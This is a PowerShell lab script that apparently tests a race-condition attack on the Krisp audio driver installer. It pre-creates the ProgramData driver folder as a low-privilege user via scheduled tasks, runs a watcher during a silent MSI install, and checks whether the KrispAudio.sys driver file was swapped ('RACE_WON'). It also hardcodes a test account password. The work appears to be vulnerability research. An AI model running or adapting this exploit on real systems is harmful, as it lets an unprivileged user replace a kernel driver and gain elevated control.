$ErrorActionPreference = 'Continue'
$pwPlain = 'Lab!Test#2026'
'=== clean ==='
Start-Process msiexec.exe -ArgumentList '/x','C:\temp\KrispDriverInstaller.msi','/qn' -Wait | Out-Null
Remove-Item 'C:\ProgramData\Krisp' -Recurse -Force -ErrorAction SilentlyContinue
'clean=' + (-not (Test-Path C:\ProgramData\Krisp))

'=== pre-create as tester with inheritable FullControl ==='
schtasks /delete /tn lab_pre3 /f 2>&1 | Out-Null
schtasks /create /tn lab_pre3 /tr 'C:\temp\pre.bat' /sc once /st 23:59 /ru tester /rp $pwPlain /rl LIMITED /f 2>&1 | Out-Null
schtasks /run /tn lab_pre3 2>&1 | Out-Null
Start-Sleep -Seconds 6
'precreated=' + (Test-Path 'C:\ProgramData\Krisp\Drivers\audio\x64')
schtasks /delete /tn lab_pre3 /f 2>&1 | Out-Null

'=== start the watcher as tester ==='
Remove-Item 'C:\temp\watch.log' -ErrorAction SilentlyContinue
schtasks /delete /tn lab_watch /f 2>&1 | Out-Null
schtasks /create /tn lab_watch /tr 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\temp\watcher.ps1' /sc once /st 23:59 /ru tester /rp $pwPlain /rl LIMITED /f 2>&1 | Out-Null
schtasks /run /tn lab_watch 2>&1 | Out-Null
Start-Sleep -Seconds 3
'watcher_started'

'=== install while the watcher runs ==='
$log = 'C:\temp\race.log'
Remove-Item $log -ErrorAction SilentlyContinue
$p = Start-Process msiexec.exe -ArgumentList '/i','C:\temp\KrispDriverInstaller.msi','/qn','/l*v',$log -Wait -PassThru
'install_exit=' + $p.ExitCode
Start-Sleep -Seconds 3

'=== watcher log ==='
Get-Content 'C:\temp\watch.log' -ErrorAction SilentlyContinue | Select-Object -First 12

'=== final file ==='
$f = 'C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys'
$i = Get-Item $f -ErrorAction SilentlyContinue
'FINAL_SIZE=' + $i.Length
'FINAL_SHA=' + (Get-FileHash $f -Algorithm SHA256).Hash.Substring(0,16)
$len = $i.Length
if ($len -eq 81080) { 'VERDICT=LEGIT_FILE_PRESENT' } elseif ($len -eq 25) { 'VERDICT=RACE_WON' } else { 'VERDICT=OTHER_' + $len }

'=== DriverInstallRun result in the log ==='
if (Test-Path $log) { Select-String -Path $log -Pattern 'DriverInstallRun|Return value 3|error' -ErrorAction SilentlyContinue | Select-Object -First 8 | ForEach-Object { $t = $_.Line.Trim(); $t.Substring(0,[Math]::Min(170,$t.Length)) } }
schtasks /delete /tn lab_watch /f 2>&1 | Out-Null